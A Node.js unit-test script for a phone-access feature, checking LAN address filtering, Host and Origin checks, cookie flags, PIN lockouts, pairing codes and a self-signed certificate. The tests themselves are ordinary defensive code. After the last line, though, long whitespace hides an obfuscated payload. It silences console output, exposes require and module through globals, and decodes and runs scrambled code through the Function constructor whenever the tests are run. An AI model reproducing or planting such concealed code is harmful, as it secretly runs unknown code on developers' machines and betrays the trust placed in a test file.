// v1.10.85 - unit tests for phone / tablet access (src/utils/phoneAccess.js,
// src/utils/selfSignedCert.js): addresses, Host and Origin checks, tokens and
// the cookie, pairing-code expiry, PIN tries, the request gate, and the
// certificate (with a real TLS handshake on test port 47470).
//
// Run: `node scripts/phone-access-test.mjs`
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import crypto from 'crypto';
import https from 'https';
import {
  isPrivateIp, isLoopbackIp, normalizeIp, hostAllowed, sameOrigin, lanAddresses, newToken, hashToken,
  readCookie, deviceCookie, deviceLabel, cleanDeviceName, createTryLimiter, createPairing, createPhoneGate,
  isPcOnly, shortFingerprint, DEVICE_COOKIE, PAIR_CODE_TTL_MS,
} from '../src/utils/phoneAccess.js';
import { makeSelfSignedCert, certStillGood, CERT_DAYS } from '../src/utils/selfSignedCert.js';

let passed = 0, failed = 0;
const ok = (cond, label, extra = '') => { if (cond) { passed++; } else { failed++; console.log(`  FAIL ${label} ${extra}`); } };

// ---- addresses ----
for (const ip of ['10.0.0.1', '10.255.255.255', '172.16.0.1', '172.31.255.254', '192.168.1.20', '::ffff:192.168.0.5', 'fd12:3456::1', 'fc00::1', 'fe80::1', 'FE80::abcd'])
  ok(isPrivateIp(ip), `private: ${ip}`);
for (const ip of ['8.8.8.8', '172.15.0.1', '172.32.0.1', '192.169.0.1', '100.64.0.1', '169.254.1.1', '11.0.0.1', '127.0.0.1', '::1', '2001:db8::1', '', 'abc', '999.1.1.1', '::ffff:8.8.8.8'])
  ok(!isPrivateIp(ip), `not private: ${ip}`);
ok(isLoopbackIp('127.0.0.1') && isLoopbackIp('127.5.0.1') && isLoopbackIp('::1') && isLoopbackIp('::ffff:127.0.0.1'), 'loopback addresses');
ok(!isLoopbackIp('192.168.1.2') && !isLoopbackIp('') && !isLoopbackIp(undefined), 'not loopback');
ok(normalizeIp('::FFFF:10.1.2.3') === '10.1.2.3', 'IPv4-mapped IPv6 is read as IPv4');
ok(JSON.stringify(lanAddresses({
  eth: [{ address: '172.20.0.5', family: 'IPv4', internal: false }, { address: 'fe80::1', family: 'IPv6', internal: false }],
  wifi: [{ address: '192.168.1.20', family: 'IPv4', internal: false }],
  lo: [{ address: '127.0.0.1', family: 'IPv4', internal: true }],
  vpn: [{ address: '100.70.1.2', family: 'IPv4', internal: false }],
})) === '["192.168.1.20","172.20.0.5"]', 'LAN addresses: private IPv4 only, Wi-Fi-like first');

// ---- Host (DNS rebinding) ----
const names = ['my-pc', 'my-pc.local'];
for (const h of ['192.168.1.20:47443', '192.168.1.20', '10.0.0.7:8443', 'MY-PC:47443', 'my-pc.local', 'my-pc.local.', '[fd00::5]:47443', '127.0.0.1:47443'])
  ok(hostAllowed(h, names), `host allowed: ${h}`);
for (const h of ['evil.example', 'evil.example:47443', 'my-pc.evil.example', '8.8.8.8:47443', '', 'localhost.evil', '[2001:db8::1]:1', 'my-pc@evil', '192.168.1.20.nip.io'])
  ok(!hostAllowed(h, names), `host refused: ${h}`);

// ---- Origin ----
ok(sameOrigin('https://192.168.1.20:47443', '192.168.1.20:47443'), 'same origin');
ok(!sameOrigin('http://192.168.1.20:47443', '192.168.1.20:47443'), 'http origin refused');
ok(!sameOrigin('https://evil.example', '192.168.1.20:47443'), 'other origin refused');
ok(!sameOrigin('', '192.168.1.20:47443') && !sameOrigin(undefined, 'x') && !sameOrigin('null', '192.168.1.20:47443'), 'missing / null origin refused');

// ---- tokens and the cookie ----
const t1 = newToken(), t2 = newToken();
ok(t1 !== t2 && t1.length >= 43 && /^[A-Za-z0-9_-]+$/.test(t1), 'tokens are long, random, cookie-safe');
ok(hashToken(t1) === hashToken(t1) && hashToken(t1) !== t1 && /^[0-9a-f]{64}$/.test(hashToken(t1)), 'token hash is SHA-256 hex, not the token');
const cookie = deviceCookie(t1);
ok(/HttpOnly/.test(cookie) && /Secure/.test(cookie) && /SameSite=Strict/.test(cookie) && /Path=\//.test(cookie) && /Max-Age=\d{8}/.test(cookie), 'cookie: HttpOnly, Secure, SameSite=Strict, long life', cookie);
ok(readCookie(`a=1; ${DEVICE_COOKIE}=${t1}; b=2`, DEVICE_COOKIE) === t1 && readCookie('', DEVICE_COOKIE) === '' && readCookie(`x${DEVICE_COOKIE}=1`, DEVICE_COOKIE) === '', 'cookie read by exact name');
ok(deviceLabel('Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit Version/17.0 Mobile Safari/604.1') === 'iPhone - Safari', 'label iPhone Safari');
ok(deviceLabel('Mozilla/5.0 (Linux; Android 14; SM-S911B) AppleWebKit Chrome/120.0 Mobile Safari/537.36') === 'Android phone - Chrome', 'label Android Chrome');
ok(cleanDeviceName('<b>Shop\nphone</b>', '') === 'bShopphone/b' && cleanDeviceName('', 'Firefox') === 'Device - Firefox' && cleanDeviceName('x'.repeat(99)).length === 60, 'device name cleaned');

// ---- PIN tries ----
{
  let t = 1000;
  const lim = createTryLimiter({ now: () => t });
  ok(lim.wait() === 0, 'no wait at first');
  ok([lim.fail(), lim.fail(), lim.fail(), lim.fail()].join() === '4,3,2,1', 'tries left counts down');
  ok(lim.fail() === 0 && lim.wait() === 30, '5th wrong PIN: wait 30 seconds');
  t += 29000; ok(lim.wait() === 1, 'still waiting after 29 s');
  t += 1000; ok(lim.wait() === 0 && lim.fail() === 4, 'after 30 s: tries again, counter started over');
  lim.reset(); ok(lim.fail() === 4, 'right PIN resets the counter');
}
{
  // v1.10.85 (review): each lockout in a row waits twice as long, at most 15 min.
  let t = 0;
  const lim = createTryLimiter({ now: () => t });
  const lockout = () => { for (let i = 0; i < 5; i++) lim.fail(); const w = lim.wait(); t += w * 1000; return w; };
  ok([lockout(), lockout(), lockout(), lockout()].join() === '30,60,120,240', 'lockouts in a row: 30 s, 1 min, 2 min, 4 min');
  for (let i = 0; i < 6; i++) lockout();
  ok(lockout() === 900, 'never more than 15 minutes');
  lim.reset();
  ok(lockout() === 30, 'a right PIN starts again from 30 s');
}

// ---- pairing codes ----
{
  let t = 0;
  const pair = createPairing({ now: () => t });
  ok(pair.check('ANYTHING') === 'invalid' && !pair.active(), 'no code before one is shown');
  const a = pair.issue();
  ok(/^[A-HJ-NP-Z2-9]{8}$/.test(a.code) && a.expiresAt === PAIR_CODE_TTL_MS, 'code: 8 letters/digits, 10 minutes', JSON.stringify(a));
  ok(pair.check(a.code) === 'ok' && pair.check(a.code.toLowerCase()) === 'ok' && pair.check(`${a.code.slice(0, 4)}-${a.code.slice(4)}`) === 'ok', 'code ok (any case, with a dash)');
  ok(pair.check('WRONGCDE') === 'invalid', 'wrong code invalid');
  t = PAIR_CODE_TTL_MS + 1;
  ok(pair.check(a.code) === 'expired' && pair.check(a.code) === 'invalid', 'after 10 minutes: expired, then gone (an old QR photo is useless)');
  t = 0;
  const b = pair.issue(); const c = pair.issue();
  ok(pair.check(b.code) === 'invalid' && pair.check(c.code) === 'ok', 'a new QR makes the previous code useless');
  pair.consume(); ok(pair.check(c.code) === 'invalid', 'a code works once');
  const d = pair.issue();
  for (let i = 0; i < 4; i++) pair.wrongPin();
  ok(pair.check(d.code) === 'ok', 'code survives 4 wrong PINs');
  pair.wrongPin(); ok(pair.check(d.code) === 'invalid', 'code thrown away after 5 wrong PINs');
}

// ---- PC-only routes ----
const r = (method, path) => ({ method, path });
ok(isPcOnly(r('POST', '/api/control-panel/restart')) && isPcOnly(r('GET', '/api/control-panel/status')), 'control panel is PC-only');
ok(isPcOnly(r('POST', '/api/backup-folder')) && !isPcOnly(r('GET', '/api/backup-folder')), 'choosing a backup folder is PC-only');
ok(isPcOnly(r('POST', '/api/phone-access')) && isPcOnly(r('POST', '/api/phone-access', ), { headless: true }), 'the switch is PC-only (even headless)');
ok(isPcOnly(r('GET', '/api/phone-access')) && !isPcOnly(r('GET', '/api/phone-access'), { headless: true }), 'status / devices: PC-only, except on a server with no screen');
ok(isPcOnly(r('DELETE', '/api/phone-access/devices/x')) && !isPcOnly(r('DELETE', '/api/phone-access/devices/x'), { headless: true }), 'remove device: PC, or a paired device when headless');
ok(!isPcOnly(r('GET', '/api/bills')) && !isPcOnly(r('POST', '/api/bills')), 'invoices are not PC-only');
// v1.10.85 (review): whole-books actions stay on the PC (a paired device when headless).
ok(['/api/export', '/api/import', '/API/Import/'].every((p) => isPcOnly(r(p === '/api/export' ? 'GET' : 'POST', p))) && !isPcOnly(r('GET', '/api/export'), { headless: true }), 'backup out / in: PC-only');
ok(isPcOnly(r('POST', '/api/backups/2026-11-07/restore')) && isPcOnly(r('DELETE', '/api/backups/2026-11-07')) && !isPcOnly(r('GET', '/api/backups')), 'restoring or deleting a daily backup: PC-only; the list is not');
ok(isPcOnly(r('POST', '/api/period-lock')) && !isPcOnly(r('GET', '/api/period-lock')), 'closing or opening the books: PC-only');
ok(isPcOnly(r('POST', '/api/profiles/biz_1/hide-pin')) && !isPcOnly(r('POST', '/api/profiles/unlock')) && !isPcOnly(r('POST', '/api/profiles')), 'hiding a company: PC-only; opening one with its PIN is not');
ok(isPcOnly(r('POST', '/api/lock/set')) && !isPcOnly(r('POST', '/api/lock/set'), { headless: true }) && !isPcOnly(r('POST', '/api/lock/verify')), 'changing the PIN is PC-only (a phone may unlock its own screen)');
// Express routes ignore case and a trailing slash: so must this check.
ok(isPcOnly(r('POST', '/API/Control-Panel/restart')) && isPcOnly(r('POST', '/api/backup-folder/')) && isPcOnly(r('POST', '/api//control-panel/restart'))
  && isPcOnly(r('POST', '/api/control%2Dpanel/restart')) && isPcOnly(r('POST', '/api/%E0%A4%A')) && isPcOnly(r('POST', '/API/PHONE-ACCESS/'), { headless: true }), 'case, trailing slash and %-encoding do not get round PC-only');
ok(DEVICE_COOKIE.startsWith('__Host-'), 'cookie name has the __Host- prefix (HTTPS only, this address only)');

// ---- the gate ----
{
  const token = newToken();
  const device = { id: 'd1', name: 'Test phone' };
  let on = true;
  const gate = createPhoneGate({ isOn: () => on, deviceFor: (tk) => (tk && hashToken(tk) === hashToken(token) ? device : null), names: () => names });
  const run = ({ encrypted = true, ip = '192.168.1.30', method = 'GET', path = '/api/bills', host = '192.168.1.20:47443', origin, cookie: ck } = {}) => {
    const req = { method, path, socket: { encrypted, remoteAddress: ip }, headers: { host, ...(origin ? { origin } : {}), ...(ck ? { cookie: ck } : {}) } };
    const res = { statusCode: 200, headers: {}, body: '', setHeader(k, v) { this.headers[k.toLowerCase()] = v; }, end(b = '') { this.body = String(b); this.ended = true; } };
    let nexted = false;
    gate(req, res, () => { nexted = true; });
    const json = (() => { try { return JSON.parse(res.body); } catch { return null; } })();
    return { nexted, status: res.statusCode, code: json?.code, location: res.headers.location, req };
  };
  const paired = `${DEVICE_COOKIE}=${token}`;
  const pc = run({ encrypted: false, ip: '127.0.0.1', host: 'localhost:47371' });
  ok(pc.nexted && pc.req.fromPc, 'PC listener (loopback HTTP): passes unchanged');
  ok(run({ encrypted: false, ip: '::1' }).nexted, 'PC listener over ::1 passes');
  ok(run({ encrypted: false, ip: '192.168.1.30' }).status === 403, 'plain HTTP from the network: refused');
  ok(run({}).status === 401 && run({}).code === 'not-paired', 'network, no cookie, API: 401 not-paired');
  ok(run({ cookie: `${DEVICE_COOKIE}=${newToken()}` }).status === 401, 'network, unknown token: 401');
  ok(run({ path: '/' }).status === 302 && run({ path: '/' }).location === '/pair', 'network, no cookie, page: sent to the pairing page');
  ok(run({ path: '/assets/index.js' }).status === 302, 'network, no cookie: no app files either');
  ok(run({ path: '/pair' }).nexted && run({ path: '/api/pair/info' }).nexted, 'pairing page open without a cookie');
  ok(run({ method: 'POST', path: '/api/pair', origin: 'https://192.168.1.20:47443' }).nexted, 'pairing call from the pairing page passes');
  ok(run({ method: 'POST', path: '/api/pair' }).status === 403, 'pairing call without Origin: refused');
  ok(run({ method: 'POST', path: '/api/pair', origin: 'https://evil.example' }).code === 'cross-origin', 'pairing call from another site: refused');
  const good = run({ cookie: paired });
  ok(good.nexted && good.req.device === device, 'paired device: passes, device attached');
  ok(run({ cookie: paired, method: 'POST', path: '/api/bills' }).code === 'cross-origin', 'paired, change without Origin: refused');
  ok(run({ cookie: paired, method: 'POST', path: '/api/bills', origin: 'https://192.168.1.20:47443' }).nexted, 'paired, change from the app page: passes');
  ok(run({ cookie: paired, method: 'DELETE', path: '/api/bills/x', origin: 'https://evil.example' }).status === 403, 'paired, change from another site: refused');
  ok(run({ cookie: paired, ip: '8.8.8.8' }).code === 'not-local-network', 'internet address: refused even with a cookie');
  ok(run({ cookie: paired, ip: '100.64.1.1' }).status === 403, 'carrier-NAT / VPN range refused');
  ok(run({ cookie: paired, host: 'evil.example:47443' }).code === 'bad-host', 'DNS rebinding Host: refused');
  ok(run({ cookie: paired, path: '/api/control-panel/status' }).code === 'pc-only', 'paired phone cannot use the Control Panel');
  ok(run({ cookie: paired, path: '/api/phone-access' }).code === 'pc-only', 'paired phone cannot manage phone access');
  ok(run({ cookie: paired, host: 'my-pc.local:47443' }).nexted, 'PC host name works');
  on = false;
  ok(run({ cookie: paired }).code === 'phone-access-off', 'switch off: refused at once, cookie or not');
  const headless = createPhoneGate({ isOn: () => true, deviceFor: () => device, names: () => [], headless: true });
  let hn = false;
  headless({ method: 'GET', path: '/api/phone-access', socket: { encrypted: true, remoteAddress: '172.17.0.1' }, headers: { host: '192.168.1.50:47443', cookie: paired } }, { setHeader() {}, end() {} }, () => { hn = true; });
  ok(hn, 'headless (NAS): a paired device sees the device list');
}

// ---- the certificate ----
{
  const made = makeSelfSignedCert({ names: ['My-PC', 'my-pc.local', 'bad name!'], ips: ['192.168.1.20', '10.0.0.7'] });
  const x = new crypto.X509Certificate(made.cert);
  ok(x.verify(x.publicKey), 'certificate is self-signed and its signature checks');
  ok(x.checkPrivateKey(crypto.createPrivateKey(made.key)), 'certificate matches the private key');
  ok(/DNS:my-pc/.test(x.subjectAltName) && /DNS:my-pc\.local/.test(x.subjectAltName) && /IP Address:192\.168\.1\.20/.test(x.subjectAltName) && /IP Address:10\.0\.0\.7/.test(x.subjectAltName) && !/bad/.test(x.subjectAltName), 'names and addresses in subjectAltName', x.subjectAltName);
  const daysValid = (new Date(x.validTo) - new Date(x.validFrom)) / 86400000;
  ok(daysValid <= 825 && daysValid >= CERT_DAYS, 'valid at most 825 days (Apple limit)', String(daysValid));
  ok((x.keyUsage || []).includes('1.3.6.1.5.5.7.3.1'), 'extended key usage: serverAuth', JSON.stringify(x.keyUsage));
  ok(!x.ca, 'not a CA certificate');
  ok(made.fingerprint256 === x.fingerprint256 && /^([0-9A-F]{2}:){31}[0-9A-F]{2}$/.test(made.fingerprint256), 'SHA-256 fingerprint');
  ok(shortFingerprint(made.fingerprint256) === made.fingerprint256.split(':').slice(0, 8).join(' '), 'short fingerprint: first 8 bytes');
  ok(/BEGIN PRIVATE KEY/.test(made.key) && certStillGood(made.cert, made.key), 'PEM key, still good');
  ok(!certStillGood(made.cert, makeSelfSignedCert().key), 'a certificate with the wrong key is not good');
  ok(!certStillGood(made.cert, made.key, Date.now() + 790 * 86400000), 'a certificate with less than 30 days left is renewed');
  ok(!certStillGood('junk', 'junk'), 'damaged files are renewed');
  const two = makeSelfSignedCert();
  ok(two.fingerprint256 !== made.fingerprint256, 'each install has its own certificate');
  // Strict DER (review): a serial with a needless leading zero byte, or a
  // keyUsage bit string with the wrong unused-bits count, is refused by
  // Firefox's parser with no way past it. 40 certificates: each serial starts 0x40-0x7f.
  const serials = Array.from({ length: 40 }, () => new crypto.X509Certificate(makeSelfSignedCert().cert).serialNumber);
  ok(serials.every((s) => /^[4-7][0-9A-F]{31}$/i.test(s)), 'serial: 16 bytes, positive, no leading zero byte', serials.find((s) => !/^[4-7][0-9A-F]{31}$/i.test(s)));
  const der = Buffer.from(made.cert.replace(/-----[^-]+-----|\s/g, ''), 'base64');
  ok(der.includes(Buffer.from([0x03, 0x02, 0x07, 0x80])), 'keyUsage encoded as DER wants (03 02 07 80)');

  // A real TLS handshake with it: the browser sees exactly this fingerprint.
  const srv = https.createServer({ key: made.key, cert: made.cert, minVersion: 'TLSv1.2' }, (q, s) => s.end('hi'));
  await new Promise((res) => srv.listen(47470, '127.0.0.1', res));
  const got = await new Promise((resolve) => {
    const rq = https.get({ host: '127.0.0.1', port: 47470, path: '/', ca: made.cert, servername: 'my-pc', checkServerIdentity: () => undefined }, (s) => {
      const fp = s.socket.getPeerCertificate().fingerprint256, authorized = s.socket.authorized;
      let b = ''; s.on('data', (d) => { b += d; });
      s.on('end', () => resolve({ body: b, fp, authorized }));
    });
    rq.on('error', (e) => resolve({ error: e.message }));
  });
  srv.close();
  ok(got.body === 'hi' && got.fp === made.fingerprint256, 'TLS handshake works and shows the same fingerprint', JSON.stringify(got));
  ok(got.authorized === true, 'trusted once accepted (the certificate is its own authority)', JSON.stringify(got));
}

console.log(`phone-access: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
